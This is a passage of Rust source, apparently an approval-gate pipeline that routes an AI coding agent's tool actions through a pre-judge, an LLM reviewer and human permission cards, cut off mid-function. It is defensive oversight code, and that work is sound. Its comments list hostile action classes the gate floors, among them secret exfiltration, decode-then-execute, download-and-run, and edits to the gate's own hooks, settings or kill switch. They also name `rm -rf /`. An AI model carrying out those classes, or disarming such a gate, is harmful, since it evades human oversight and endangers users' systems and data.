//! `owlka-approval-pipeline` — the COMPOSITION layer (T4): the ONLY crate that
//! names all five approval services. It wires the five stage traits together with
//! real control flow, calling whatever impls the caller passes (the real services
//! via [`decide_default`] / [`deliver_decision_card_default`]; injected mock LLM
//! legs from the conformance suite via the generic [`decide`]).
//!
//! `decide` is the per-action gate the desktop's PreToolUse intercept calls. It
//! must be fast and must not depend on IPC/network reliability (the LLM calls in
//! stages 2–3 are already out-of-process inside their impls).
//!
//! DEPENDENCIES (the genuinely-independent invariant): the contract + the five
//! service crates ONLY. It is the SOLE composer — the one crate allowed to depend
//! on more than one service. It never reaches into `tier3`/`tier4`/`rpc_engine`.

use owlka_approval_card_delivery::CardDeliveryService;
use owlka_approval_contract::{
    ActionContext, CardContent, CardDelivery, CardKind, ComputedFacts, Decision, DecisionArm,
    DecisionCardInput,
    DecisionCardWriter, InvestigationInputs, JudgeOutcome, PermissionCardInput,
    PermissionCardWriter, PreJudge, PreJudgeBucket, Reviewer, ReviewerDecision, ReviewerVerdict,
    SessionKind,
    SessionMode,
};
pub use owlka_approval_permission_card_writer::PermissionCardWriterService;
use owlka_approval_reviewer::ReviewerService;

// ── Spine facade re-exports ──────────────────────────────────────────────────
// The pipeline is the SOLE crate that names the approval services. The desktop
// app consumes two of them for NON-COMPOSING auxiliary tasks — the orthogonal
// catastrophe-wrapper probe (`PreJudgeService`, run before the wrappers; the real
// decision still flows through `decide_default`) and the off-hot-path background
// decision-card UPGRADE (`DecisionCardWriterService`, design §5) — so it reaches
// them THROUGH the pipeline (these `pub use` re-exports) rather than depending on
// the service crates directly. This keeps the desktop's approval-spine dependency
// exactly "pipeline + contract + leaves" (design §2 T5) and leaves the pipeline as
// the only crate that names more than one service (independence checklist #3).
pub use owlka_approval_decision_card_writer::DecisionCardWriterService;
pub use owlka_approval_pre_judge::PreJudgeService;
/// ASYNC-GATE continuation (the async-gate design): the desktop's
/// background REVIEWER COMPLETION re-runs the SAME Stage-2 reviewer with a real
/// wall-clock budget (minutes — it is off the blocking hook path). Re-exported
/// here so the desktop reaches the reviewer THROUGH the pipeline, exactly like
/// the two auxiliary services above — the pipeline stays the only crate that
/// names more than one approval service (independence checklist #3).
pub use owlka_approval_reviewer::review_with_budget;
/// CARD-QUALITY GATE, PATH D (issue #1025's follow-up). The async-gate REVIEWER COMPLETION
/// (`reviewer_completion.rs`) must apply the SAME "an Escalate with no stated concern resumes
/// silently" rule this crate's `judge`/`decide_traced` apply inline, or a class resumed inline but
/// carded on the continuation (or the reverse) is a silent clear or a needless card. Re-exported here
/// rather than the desktop depending on `owlka-approval-reviewer` directly — the desktop binary names
/// no service crate (see that crate's own `[dev-dependencies]` comment), reaching the reviewer only
/// through this composer, exactly like [`review_with_budget`] above.
pub use owlka_approval_reviewer::card_quality_gate::escalate_states_no_concern;
/// DEDUP-1: the resolved ACTION-IDENTITY of a push-shaped command (`push:<kind>:<repo>:<branch>`),
/// re-exported for the gate hook's norm-key derivation — retry dedup + approval honour key on it so a
/// re-worded retry wrapper (test prefix, retry loop, display plumbing) folds onto ONE card.
pub use owlka_approval_pre_judge::push_identity::resolved_push_identity;
/// DEDUP-1 v3: the resolved RESOURCE-CAPABILITY identity of an action whose decision is about a
/// resource rather than a command string (`read:<path>` / `write:<path>` / `delete:<path>`),
/// re-exported for the same norm-key derivation. Closes the 105-card read-retry cascade, where every
/// retry reworded itself and minted a fresh textual key.
pub use owlka_approval_pre_judge::resource_identity::resolved_resource_identity;

/// PRODUCTION WIRING — the single permission-gate entry point the live PreToolUse
/// intercept will call at cutover. Composes the real five services via the generic
/// [`decide`]; the only reason `decide` is generic is so the conformance suite can
/// inject mocked LLM legs. The live hook passes nothing but `ctx`.
///
/// LIVE: `examples/owlka-gate1-hook.rs` calls `decide_default(&ctx)` as the
/// production permission-gate seam (the archive guard enforces the hook routes
/// the decision through it). Cutover has landed — this is the real gate, not a
/// stub. (Corrected: an earlier comment said "NOT YET LIVE / no call site".)
pub fn decide_default(ctx: &ActionContext) -> Decision {
    decide(
        ctx,
        &PreJudgeService,
        &ReviewerService,
        &PermissionCardWriterService,
        &CardDeliveryService,
    )
}

/// ASYNC-GATE §4.1 hand-off seam (the async-gate design). Called by the
/// pipeline EXACTLY when the inline reviewer window elapsed WITHOUT a usable verdict (the total-outage
/// shape, [`owlka_approval_contract::ReviewerVerdict::no_usable_verdict`]) — never for a substantive
/// escalate, never for an approve. The callback POSTs the durable `review_pending` hand-off row (the
/// hook owns the transport: gate_key / norm_key / window / ask-server port) and returns `true` iff the
/// row was DURABLY created — only then may the gate return [`Decision::Held`]; on `false` (server
/// down, POST failed) the pipeline falls straight back to today's honest outage card, because a hold
/// that nobody will continue must never be created (fail-safe posture; the approval spec owl/bypass: deny
/// not ask).
pub type ReviewHandOff<'a> = dyn Fn(&ActionContext, &ComputedFacts) -> bool + 'a;

/// PRODUCTION WIRING for the async-gate path: [`decide_default`] plus the §4.1
/// elapsed-window hand-off. The live hook calls THIS entry point only when the
/// step-1 flag (`~/.claude/owlka_async_gate.json`) is ON; with the flag OFF it
/// calls [`decide_default`], which never consults a hand-off — byte-identical
/// behaviour to today.
pub fn decide_default_with_handoff(ctx: &ActionContext, hand_off: &ReviewHandOff) -> Decision {
    decide_with_handoff(
        ctx,
        &PreJudgeService,
        &ReviewerService,
        &PermissionCardWriterService,
        &CardDeliveryService,
        Some(hand_off),
    )
}

/// The way a card would be MALFORMED — the Path B trigger. Re-exported from the reviewer crate (the
/// single home of the classification, alongside Path A) so the hook can name it when building the
/// [`RegenLedger`] closure.
pub use owlka_approval_reviewer::card_quality_gate::MalformedCard;

/// CARD-QUALITY GATE, PATH B — the DURABLE retry seam. Called by the pipeline EXACTLY when the card it
/// is about to author would be MALFORMED
/// ([`owlka_approval_reviewer::card_quality_gate::card_is_malformed_for_regeneration`]) and the
/// human-decision floor does not apply — never for a well-formed card, never for a floor, never for a
/// reviewer outage (an outage is handed off / carded, never bounced).
///
/// The gate is ONE synchronous call per action, so an in-memory counter cannot
/// span the separate hook invocations a bounce-and-re-issue produces. This
/// callback is the hook's durable counter: it reads and ADVANCES a count keyed
/// on a stable fingerprint of the action + session/agent (the hook owns the key
/// and the file), then returns whether the budget still has room to BOUNCE, or
/// is EXHAUSTED. On `Bounce` it MUST have durably recorded the advance; on
/// `Exhausted` it MUST reset the count so a genuinely-new later attempt of the
/// same action starts fresh.
pub type RegenLedger<'a> =
    dyn Fn(&ActionContext, &ComputedFacts, MalformedCard) -> RegenVerdict + 'a;

/// The [`RegenLedger`]'s answer.
pub enum RegenVerdict {
    /// The budget has room: BOUNCE the action back to the producing agent
    /// carrying this agent-facing `reason` (the advance is already durably
    /// recorded). The pipeline returns [`Decision::BounceBackToRegenerate`].
    Bounce { reason: String },
    /// The budget is spent (and has now been reset). The pipeline applies the
    /// hard #831 terminal invariant IN THE COMPOSER: a reversible/read-only
    /// action terminates in [`Decision::AutoApprove`]; an irreversible action
    /// FAILS TOWARD SHOWING its best-effort card — never a silent auto-approve.
    Exhausted,
}

/// The honest note (#831 invariant 2) folded into the stakes of an IRREVERSIBLE
/// action's best-effort card when Path B's retries were spent without the card
/// becoming well-formed. Deliberately plain and short: the card is shown
/// BECAUSE it could not be fully resolved, and the reader must decide with that
/// stated. Card-face-safe (it rides the floor's rendered stakes).
pub const REGEN_COULD_NOT_FULLY_RESOLVE_NOTE: &str =
    "Owlka asked the agent to explain this step more clearly but could not fully \
     resolve it, so it is shown as-is for you to decide.";

/// PRODUCTION WIRING for the card-quality Path B path: [`decide_default`] plus BOTH the OPTIONAL
/// async-gate §4.1 hand-off and the OPTIONAL Path B durable retry seam. The live hook calls THIS —
/// passing `hand_off` only when the async-gate flag is on, and always passing the regen ledger. With
/// both `None` it is byte-identical to [`decide_default`].
pub fn decide_default_with_regen(
    ctx: &ActionContext,
    hand_off: Option<&ReviewHandOff>,
    regen: Option<&RegenLedger>,
) -> Decision {
    decide_traced(
        ctx,
        &PreJudgeService,
        &ReviewerService,
        &PermissionCardWriterService,
        &CardDeliveryService,
        hand_off,
        regen,
    )
    .0
}

/// PRODUCTION WIRING — the structured-answer (decision-card) entry point, wiring
/// the real decision-card writer + the one card-delivery service. The live
/// "Claude requests a decision" path will call this at cutover.
pub fn deliver_decision_card_default(session_kind: SessionKind, input: DecisionCardInput) -> Decision {
    deliver_decision_card(
        session_kind,
        input,
        &DecisionCardWriterService,
        &CardDeliveryService,
    )
}

/// Run the full permission gate for ONE action: classify → judge → reviewer →
/// card. Returns the terminal [`Decision`] the hook consumes.
///
/// CONTROL FLOW (the spec's data flow, exactly):
///  0. ANTI-LOCKOUT — if the command-line permissions kill switch is on
///     (`ctx.permissions_bypass`), bypass ALL approvals: return
///     [`Decision::Bypassed`] before anything else (spec emergency unblock).
///  1. RAW-1 — a raw tab uses Claude-standard permissions; return
///     [`Decision::Standard`] immediately, never a card. (Owlka-app sessions
///     continue.)
///  2. Pre-judge computes [`ComputedFacts`] and a [`PreJudgeBucket`] (GATE-1:
///     reversibility decides; the scary pattern is only a hint forward).
///  3. The judge maps the bucket — and, for NEEDS-JUDGEMENT, the reviewer leg —
///     to one of the four [`JudgeOutcome`]s.
///  4. On [`JudgeOutcome::EscalateCard`] (T4-4), the card-route rule applies first: in
///     `SessionMode::Assisted`, unless the action is money ([`ComputedFacts::is_money_spend`]), the
///     action is DENIED BACK TO THE AGENT ([`Decision::ReviewerDeniedToAgent`]) instead of carded —
///     "in assisted mode the user gets a card only when money is being spent". Otherwise (money, or
///     `SessionMode::FullAuto`) the permission card writer is fed the COMPLETE [`PermissionCardInput`]
///     (resolved action + concrete stakes from the pre-judge facts + reviewer reasoning + last 5
///     turns) and the card-delivery service mints + delivers the card.
///
/// MODE NOTE (Assisted vs FullAuto): both modes auto-approve T4-1 and auto-decline T4-2. For the
/// needs-judgement middle they now DIVERGE (FULL-AUTO THRESHOLD, "option a"):
///   * ASSISTED — the reviewer leg runs; a reviewer escalation is now DENIED
///     back to the agent rather than carded, except for money (see step 4
///     above); a reviewer approve runs surfaced.
///   * FULL_AUTO — the gate auto-approves the WHOLE middle with no reviewer and no card, EXCEPT (a)
///     the fixed CARD-class catastrophe set ([`ComputedFacts::catastrophe_card`]: publish/make-public,
///     secret exfil, printer estop/FIRMWARE_RESTART, decode-then-execute), which still cards (and is
///     never auto-approved away) — this is the over-card fix; and (b) the MANDATORY-REVIEWER class
///     ([`ComputedFacts::mandatory_review`]: third-party download-and-run bar), which goes to the
///     reviewer leg even in full_auto (approve → run unattended; escalate → card); and (c) the
///     SAFETY-LAYER floor ([`ComputedFacts::safety_net`]: anything that could disarm the gate itself —
///     the hook scripts, `settings*.json`, the owner break-glass sentinel, launchd plists, the master
///     kill-switch clear, untrusted workspace execution/writes, unverifiable ssh/scp, send/publish
///     tools), which ALWAYS cards. (c) was specified from the start and never wired: see the comment
///     on the floor in `judge`.
/// The mode + connectors travel inside `ctx` to the [`Reviewer`] impl, which
/// decides single-vs-triple fan-out. Whether an *assisted* session shows a
/// non-permission informational notice for a reviewer-APPROVED action is a
/// delivery/UX concern outside this gate and is deliberately NOT decided here.
pub fn decide<P, R, W, C>(
    ctx: &ActionContext,
    pre_judge: &P,
    reviewer: &R,
    permission_writer: &W,
    card_delivery: &C,
) -> Decision
where
    P: PreJudge,
    R: Reviewer,
    W: PermissionCardWriter,
    C: CardDelivery,
{
    decide_with_handoff(ctx, pre_judge, reviewer, permission_writer, card_delivery, None)
}

/// [`decide`] plus the OPTIONAL async-gate §4.1 hand-off. `hand_off: None` is byte-identical to
/// [`decide`] (and IS `decide` — the flag-off / conformance default). With `Some(hand_off)`, exactly
/// ONE new arm exists: an escalation whose reviewer verdict is the TOTAL-OUTAGE shape (window elapsed,
/// no leg returned a usable verdict) first offers the action to the hand-off; if the hand-off durably
/// records the `review_pending` row it returns `true` and the gate answers [`Decision::Held`] (hold
/// wording) instead of minting the outage card — the desktop app's reviewer completion then re-runs
/// the reviewer with a real budget and either auto-resumes or raises the proper card. A hand-off
/// failure (`false`) falls through to today's outage card. A SUBSTANTIVE escalate (any leg with a real
/// verdict) never consults the hand-off and cards exactly as today.
pub fn decide_with_handoff<P, R, W, C>(
    ctx: &ActionContext,
    pre_judge: &P,
    reviewer: &R,
    permission_writer: &W,
    card_delivery: &C,
    hand_off: Option<&ReviewHandOff>,
) -> Decision
where
    P: PreJudge,
    R: Reviewer,
    W: PermissionCardWriter,
    C: CardDelivery,
{
    decide_traced(ctx, pre_judge, reviewer, permission_writer, card_delivery, hand_off, None).0
}

/// [`decide_with_handoff`] plus the [`DecisionArm`] that produced the decision.
///
/// THE SAME CODE PATH, not a parallel one: `decide_with_handoff` is a thin
/// wrapper that drops the arm. A second implementation of the arm order is
/// exactly the drift this record exists to prevent, so there is only ever one.
///
/// The arm is a RECORD. Nothing in the gate branches on it.
pub fn decide_traced<P, R, W, C>(
    ctx: &ActionContext,
    pre_judge: &P,
    reviewer: &R,
    permission_writer: &W,
    card_delivery: &C,
    hand_off: Option<&ReviewHandOff>,
    regen: Option<&RegenLedger>,
) -> (Decision, DecisionArm)
where
    P: PreJudge,
    R: Reviewer,
    W: PermissionCardWriter,
    C: CardDelivery,
{
    // 0. Anti-lockout: the command-line permissions kill switch bypasses ALL
    //    approvals (spec emergency unblock). Checked before everything else.
    if ctx.permissions_bypass {
        return (Decision::Bypassed, DecisionArm::Bypassed);
    }

    // 1. RAW-1: raw tabs never reach the judge and never card.
    if matches!(ctx.session_kind, SessionKind::RawTab) {
        return (Decision::Standard, DecisionArm::RawTab);
    }

    // 2. Pre-judge → facts + bucket.
    let (facts, bucket) = pre_judge.pre_judge(ctx);

    // 2a. A CONNECTOR SEND to other people has its own arm, ahead of every judged arm and every floor:
    //     the reviewer always reads it, an approval sends it, and anything else goes back to the
    //     assistant to ask. It never cards, in either mode. See `connector_send`. A deny-class
    //     catastrophe is still terminal first.
    if let Some(send) = &facts.connector_send {
        if !matches!(bucket, PreJudgeBucket::AutoDecline) {
            return connector_send::decide(ctx, reviewer, &facts, send);
        }
    }

    // 3. Judge: bucket (+ reviewer for the middle) → one of four outcomes,
    //    plus the ARM that produced it (a record; nothing branches on it).
    let (outcome, arm) = judge(ctx, reviewer, &facts, bucket);

    // 4. Outcome → decision, minting a card only on escalation.
    let decision = match outcome {
        JudgeOutcome::AutoApprove => Decision::AutoApprove,
        JudgeOutcome::AutoDecline { reason } => Decision::AutoDecline { reason },
        JudgeOutcome::ProvenNoopDeny { reason, receipt } => {
            Decision::ProvenNoopDenied { reason, receipt }
        }
        JudgeOutcome::ReviewerApproved { run_unattended } => {
            Decision::ReviewerApproved { run_unattended }
        }
        JudgeOutcome::EscalateCard(verdict) => {
            // CARD-QUALITY GATE, PATH D (issue #1025's same-day follow-up). The live complaint: a probe script
            // written into a scratch folder was escalated, and the card's own text admitted "gave no specific
            // worry, only a description of what it does … This card exists because a flagged action without a
            // stated concern still goes to you" — the card bar §4's own rule, stated by the card, then violated by
            // shipping it anyway ("if you cannot write the worry, do not write the card").
            //
            // SCOPE, DELIBERATELY WIDER THAN PATH A: this is checked for EVERY
            // arm, including the three floors that discard an Approve for
            // anything on the fixed list — a reviewer that could find nothing
            // to say beyond a description has, in substance, approved (see
            // `owlka_approval_reviewer::card_quality_gate`'s module doc for the
            // same reasoning applied to Path A/B), so a no-concern Escalate is
            // treated exactly like a genuine Approve: gated on
            // `!facts.is_fixed_catastrophe`, never on the arm. A seven-list
            // member still cards regardless of what the reviewer's prose says
            // or omits.
            //
            // MONEY FLOOR (follow-up to CARD-ROUTE): also gated on `!money_forces_a_card`, for the same "always
            // ask for money" reason as everywhere else in this file — a no-concern Escalate on a money action
            // must reach the user exactly like a genuine Approve now does, not resolve to a silent run.
            if !facts.is_fixed_catastrophe
                && !money_forces_a_card(ctx, &facts)
                && owlka_approval_reviewer::card_quality_gate::escalate_states_no_concern(
                    &verdict, &facts,
                )
            {
                return (
                    Decision::ReviewerApproved {
                        run_unattended: matches!(ctx.mode, SessionMode::FullAuto),
                    },
                    DecisionArm::EscalateNoConcernAutoApprove,
                );
            }
            // CARD-QUALITY GATE, PATH A (the desktop app issue #831): "if the reviewer concludes harmless/read only
            // then the hook should auto approve." Defence in depth on top of an earlier change's classifier fixes — before
            // authoring or showing anything, check whether the reviewer's OWN verdict, in its own words,
            // affirmatively concluded the action is harmless/read-only/ reversible with no adverse concern
            // despite escalating (the exact live bug: "Claude gave no reason" + reviewer "harmless as written",
            // still carded).
            //
            // SCOPE, DELIBERATE (see `owlka_approval_reviewer::card_quality_gate` module doc): consulted ONLY
            // when this arm HONOURS the reviewer's verdict (`!arm.discards_reviewer_verdict()`). The three floor
            // arms (catastrophe-card, safety-net, safety-net-source) must keep carding regardless of what the
            // reviewer concludes — that is the human-in-the-loop floor the P0 fix restored, and this gate must
            // never relax it, so it is never even asked there.
            //
            // MONEY FLOOR (follow-up to CARD-ROUTE): also gated on `!money_forces_a_card` — a money action the
            // reviewer's own text reads as harmless must still reach the user, never auto-approve.
            if !arm.discards_reviewer_verdict()
                && !money_forces_a_card(ctx, &facts)
                && owlka_approval_reviewer::card_quality_gate::verdict_is_affirmatively_harmless(
                    &verdict, &facts,
                )
            {
                return (Decision::AutoApprove, DecisionArm::CardQualityAutoApprove);
            }
            // ASYNC-GATE §4.1 HAND-OFF (behind the step-1 flag — `hand_off` is
            // `Some` only when the hook read the flag ON). ONLY the total-outage
            // shape hands off: the window elapsed and no reviewer leg returned a
            // usable verdict, so nothing has actually been reviewed yet — the
            // long-budget continuation re-runs the SAME reviewer off the hook.
            // A substantive escalate is a real verdict and cards as today.
            // Note this covers the catastrophe-card grounding pass too: a
            // catastrophe whose reviewer outaged is handed off, and the
            // continuation's catastrophe mirror STILL cards it regardless of the
            // re-run's verdict (reviewer_completion) — it just cards with real
            // findings instead of the outage line. If the hand-off cannot
            // durably record the row (`false`), fall through to today's outage
            // card: a hold nobody will continue must never be created.
            if let Some(hand_off) = hand_off {
                if verdict.no_usable_verdict() && hand_off(ctx, &facts) {
                    return (Decision::held_still_thinking(), arm);
                }
            }
            // CARD-QUALITY GATE, PATH B (the desktop app issue #831)
            //
            // Path A did NOT fire (the reviewer stated no affirmative-harmless
            // verdict), the floor does not apply, and — the guard below — the
            // reviewer produced a USABLE verdict (an outage was handed off /
            // cards as today; bouncing to the agent cannot fix a reviewer that
            // did not run). If the card the writer is about to author would be
            // MALFORMED / missing obvious required info, bounce it back to the
            // producing agent to regenerate BEFORE anything is shown, bounded by
            // the hook's DURABLE per-action retry counter (`regen`, `Some` on
            // the live path; `None` in conformance / flag-off => today's card).
            //
            // SCOPE identical to Path A: only from a verdict-honouring arm
            // (`!arm.discards_reviewer_verdict()`), and the predicate itself
            // refuses on any floor class as belt-and-braces.
            let mut regen_exhausted = false;
            if let Some(regen) = regen {
                if !arm.discards_reviewer_verdict() && !verdict.no_usable_verdict() {
                    // The UNTRUSTED agent reason is plumbed to the card writer by
                    // this crate already (below); Path B reads only whether ONE
                    // was supplied, never its text, and only to ask for a better
                    // card — never to lower a verdict.
                    let agent_gave_reason = ctx
                        .agent_reason
                        .as_ref()
                        .map(|r| !r.text.trim().is_empty())
                        .unwrap_or(false);
                    if let Some(kind) =
                        owlka_approval_reviewer::card_quality_gate::card_is_malformed_for_regeneration(
                            agent_gave_reason,
                            &verdict,
                            &facts,
                        )
                    {
                        match regen(ctx, &facts, kind) {
                            RegenVerdict::Bounce { reason } => {
                                return (Decision::BounceBackToRegenerate { reason }, arm);
                            }
                            RegenVerdict::Exhausted => {
                                // THE HARD #831 INVARIANT, applied in the pure
                                // composer so it is pinned by conformance rather
                                // than trusted to the hook: only a reversible /
                                // read-only action outside the floor may
                                // terminate in auto-approve after the retries are
                                // spent (the card bar §4 — if no worry can be
                                // written, no card should exist). An IRREVERSIBLE
                                // action FAILS TOWARD SHOWING: it falls through to
                                // author + deliver its best-effort card, with the
                                // honest could-not-fully-resolve note folded into
                                // the stakes below. NEVER a silent auto-approve.
                                //
                                // MONEY FLOOR (follow-up): also excluded here — a money action must never terminate in a silent
                                // auto-approve just because the malformed-card retries ran out and it happens to be reversible.
                                if facts.reversibility.reversible
                                    && !facts.catastrophe_card
                                    && !facts.safety_net
                                    && !money_forces_a_card(ctx, &facts)
                                {
                                    return (
                                        Decision::AutoApprove,
                                        DecisionArm::CardQualityAutoApprove,
                                    );
                                }
                                regen_exhausted = true;
                            }
                        }
                    }
                }
            }
            // the card-route rule: a concern goes back to the agent to put right, and the user is not
            // interrupted. So in ASSISTED mode the only thing that still reaches the user as a
            // card is money (`facts.is_money_spend`). Every other escalation reaching this point — including a
            // fixed-catastrophe-list member, which used to card regardless of the reviewer's verdict — is now
            // DENIED BACK TO THE PRODUCING AGENT, carrying the reviewer's own concern (and its stated fix, when
            // it gave one) so the agent can self-correct and retry, or tell the user in its ordinary chat reply
            // if it genuinely needs him. That reply is an ordinary message, never a blocking card.
            //
            // FULL AUTO IS UNCHANGED — this is scoped to `SessionMode::
            // Assisted` only. Those floor arms already card a genuine escalate
            // in full auto too (see arms 2/2b/2c's own doc above), and nothing
            // here touches that: full auto falls straight through to the
            // unchanged card-authoring code below.
            //
            // Placed AFTER Path A/B/D and the async hand-off (all three still
            // apply in full first — they can turn this into a silent approve,
            // a bounce-and-retry, or a hold, which are all better outcomes
            // than either a card or a deny) and carries `regen_exhausted`'s
            // honest note when Path B's retries were spent without the card
            // becoming well-formed, exactly like the card path below did.
            if matches!(ctx.mode, SessionMode::Assisted) && !facts.is_money_spend {
                let concern = match &facts.system_flag {
                    Some(flag) => format!("{}\n\n{}", facts.concrete_stakes, flag),
                    None => facts.concrete_stakes.clone(),
                };
                let concern = if regen_exhausted {
                    format!("{REGEN_COULD_NOT_FULLY_RESOLVE_NOTE}\n\n{concern}")
                } else {
                    concern
                };
                let reason = if verdict.reasoning.trim().is_empty() {
                    concern
                } else {
                    format!("{concern}\n\n{}", verdict.reasoning)
                };
                // What a card for this refusal would be written from, kept with
                // the refusal for the agent-requested decision. No writer runs
                // and nothing is delivered here. See
                // `Decision::ReviewerDeniedToAgent::card_brief`.
                // ONLY when the reviewer actually answered. An outage (every
                // leg failed) refuses the step too, but no reviewer said no, so
                // a card opening "after Owlka's reviewer said no" would be
                // false: that refusal carries no brief and names no route.
                let card_brief = (!verdict.no_usable_verdict())
                    .then(|| Box::new(escalation_brief(ctx, &facts, &verdict, regen_exhausted)));
                return (
                    Decision::ReviewerDeniedToAgent { reason, card_brief },
                    DecisionArm::ReviewerDeniedToAgent,
                );
            }
            let brief = escalation_brief(ctx, &facts, &verdict, regen_exhausted);
            // The INSTANT deterministic substantive floor (no LLM), shown on the
            // phone immediately; the investigator upgrades it in place later.
            let mut content = permission_writer.write(permission_card_input(&brief));
            content.investigation = Some(brief);
            let card = card_delivery.deliver(content, CardKind::Permission);
            Decision::Carded(card)
        }
    };
    (decision, arm)
}

/// Everything an escalation's card is written from, gathered at the one point
/// that holds the resolved action, the computed facts, the reviewer's verdict
/// and the action together. PURE DATA: no writer runs and nothing is delivered.
///
/// One function, two callers, so they cannot drift. The card path writes and
/// delivers a card from it. The assisted deny-back-to-agent path does neither:
/// it hands the result back on [`Decision::ReviewerDeniedToAgent`], so that if
/// the assistant then deliberately asks for the customer's decision
/// (`owlka-ask-owner`) the card shows the reviewer's concern from THIS refusal.
fn escalation_brief(
    ctx: &ActionContext,
    facts: &ComputedFacts,
    verdict: &ReviewerVerdict,
    regen_exhausted: bool,
) -> InvestigationInputs {
    // SYSTEMIC-DEFECT FLAG: a "Found while checking:" line the pre-judge discovered (e.g. a merge-check
    // assuming 'main' on a 'master' repo) rides the card's computed stakes AND the investigator's
    // findings, so the reader is told about the broken tool — it is never lost with the card. (It ALSO
    // lands in the decisions feed as a flagged item at the hook.) HOW MANY REVIEWER LEGS ACTUALLY
    // ANSWERED. Counted here, at the one point in the program that holds the real `ReviewerVerdict`, and
    // carried with the card so no later stage has to infer it from prose. A leg that was ATTEMPTED and
    // failed reviewed nothing, so only legs carrying a decision count.
    let legs_ran =
        verdict.legs.iter().filter(|l| l.decision.is_some()).count() as u32;
    let card_stakes = {
        let base = match &facts.system_flag {
            Some(flag) => format!("{}\n\n{}", facts.concrete_stakes, flag),
            None => facts.concrete_stakes.clone(),
        };
        // PATH B fail-toward-showing (#831 invariant 2): an irreversible
        // action whose card could not be made well-formed after the
        // retries is SHOWN with an honest note rather than auto-approved.
        if regen_exhausted {
            format!("{REGEN_COULD_NOT_FULLY_RESOLVE_NOTE}\n\n{base}")
        } else {
            base
        }
    };
    let card_findings = match &facts.system_flag {
        Some(flag) => {
            if verdict.reasoning.trim().is_empty() {
                flag.clone()
            } else {
                format!("{}\n\n{}", verdict.reasoning, flag)
            }
        }
        None => verdict.reasoning.clone(),
    };
    // The COMPLETE brief for the Opus investigator's background upgrade.
    // `decide` is the only place that holds the resolved action + computed
    // facts + the reviewer's verdict + the action `ctx` together, so it
    // captures them here. It rides on the floor card's `investigation`
    // field (non-rendered); the hook persists it on the floor row and the
    // background seam reads it back to run the read-only Opus investigator.
    InvestigationInputs {
        resolved_action: facts.resolved_action.clone(),
        concrete_stakes: card_stakes,
        reviewer_findings: card_findings,
        last_5_turns: ctx.last_5_turns.clone(),
        // The read-only investigator explores from here. Prefer the pre-judge's EFFECTIVE git dir (`cd X &&
        // git push` runs in X): anchoring at the raw action cwd made the upgraded prose describe the WRONG
        // repo even after the computed stakes were fixed (J-8).
        cwd: facts
            .action_dir
            .clone()
            .unwrap_or_else(|| ctx.cwd.to_string_lossy().into_owned()),
        command: ctx.command.clone(),
        // The literal target of a non-shell step, so the background
        // writer rebuilds the same input the instant floor had.
        action_literal: owlka_approval_contract::action_literal_for(
            &ctx.tool,
            &ctx.tool_input,
        ),
        is_menu: false,
        option_labels: Vec::new(),
        // The reviewer stage's deterministic VERDICT LINE (round 10) —
        // persisted with the floor row so the background writer can
        // upgrade it into the generated card-specific sentence.
        reviewer_verdict_line: verdict.verdict_line.clone(),
        // The agent's OWN stated reason (UNTRUSTED), persisted with the
        // floor row so the background writer sees the same intent
        // evidence the instant floor did — and so an "Explain this" tap
        // has a slot to write its answer into.
        agent_reason: ctx.agent_reason.clone(),
        reviewer_legs_ran: legs_ran,
    }
}

/// The writer's input for a brief. The same mapping for a card raised by the
/// gate and for one the assistant asked for, so the two cards are written from
/// identical material.
pub fn permission_card_input(brief: &InvestigationInputs) -> PermissionCardInput {
    PermissionCardInput {
        resolved_action: brief.resolved_action.clone(),
        concrete_stakes: brief.concrete_stakes.clone(),
        reviewer_reasoning: brief.reviewer_findings.clone(),
        last_5_turns: brief.last_5_turns.clone(),
        // Owner order: the writer gets the RAW COMMAND alongside the computed facts, never blind to what will
        // run.
        raw_command: brief.command.clone(),
        // THE LITERAL TARGET of a non-shell step (the file an edit will
        // change). `raw_command` is `None` for every non-Bash tool, and the
        // ASSESSMENT-FAILED card read only that field, so a file edit reached
        // the owner claiming there was nothing to check it against.
        action_literal: brief.action_literal.clone(),
        transcript_path: None,
        // The deterministic verdict line rides to the instant floor so the
        // card face carries an honest complete sentence from the first render
        // (round 10, defect class A).
        reviewer_verdict_line: brief.reviewer_verdict_line.clone(),
        // The agent's OWN stated reason (UNTRUSTED). Card-writer material
        // only: it reached this struct without passing through the pre-judge,
        // the classifier or the reviewer leg, and a source scan keeps it so.
        agent_reason: brief.agent_reason.clone(),
        reviewer_legs_ran: brief.reviewer_legs_ran,
    }
}

/// The instant deterministic card (no model call) for a brief, with the brief
/// attached for the background writer. Not delivered: the caller posts it.
/// The gate hook uses this to raise an AGENT-REQUESTED decision from the brief
/// a refusal carried.
pub fn card_content_for_brief(brief: InvestigationInputs) -> CardContent {
    let mut content = PermissionCardWriterService.write(permission_card_input(&brief));
    content.investigation = Some(brief);
    content
}

/// THE MONEY FLOOR, ON APPROVE TOO (follow-up to CARD-ROUTE). A `MoneySpend` action must reach the
/// user as a card EVERY time in assisted mode, including a genuine reviewer Approve — the one addition
/// CARD-ROUTE's "money still cards" rule needed, since every arm below otherwise lets an Approve run
/// straight through with `is_fixed_catastrophe` as the only verdict-overriding guard.
///
/// SCOPED TO ASSISTED, DELIBERATELY. Full auto is unchanged — the user's explicit choice, restated for
/// money exactly as it already holds for every other class this file floors: a full-auto Approve on
/// money still runs unattended, same as before this fix.
///
/// NEVER GENERALISED to a rationed (non-money) spend: "let the reviewer
/// decide for resources (eg build slots)" is the other half of the same
/// sentence, and `RationedSpend` stays on `is_fixed_catastrophe`'s own
/// unconditional-card list, entirely separate from this flag.
fn money_forces_a_card(ctx: &ActionContext, facts: &ComputedFacts) -> bool {
    matches!(ctx.mode, SessionMode::Assisted) && facts.is_money_spend
}

/// The unified judge: map a pre-judge bucket to a [`JudgeOutcome`], invoking the
/// reviewer leg only for [`PreJudgeBucket::NeedsJudgement`] (T4-3). Exhaustive —
/// every bucket and every reviewer decision is handled with no catch-all.
fn judge<R>(
    ctx: &ActionContext,
    reviewer: &R,
    facts: &ComputedFacts,
    bucket: PreJudgeBucket,
) -> (JudgeOutcome, DecisionArm)
where
    R: Reviewer,
{
    // 0. PROVEN NO-OP bounce: the pre-judge deterministically proved the action would change nothing (a
    //    whole-command delete whose every literal target is confirmed absent at a confirmed cwd). By
    //    definition safe AND declinable with zero consequences, so the ideal outcome is to reject it as
    //    unneeded BEFORE it reaches the customer — no card, no reviewer. It is checked FIRST: the strict
    //    pre-judge bar means a proven no-op can never be a real catastrophe (`rm -rf /` never has all
    //    targets absent), so bouncing it never masks a dangerous action.
    if let Some(noop) = &facts.proven_noop {
        return (
            JudgeOutcome::ProvenNoopDeny {
                reason: noop.deny_reason.clone(),
                receipt: noop.receipt.clone(),
            },
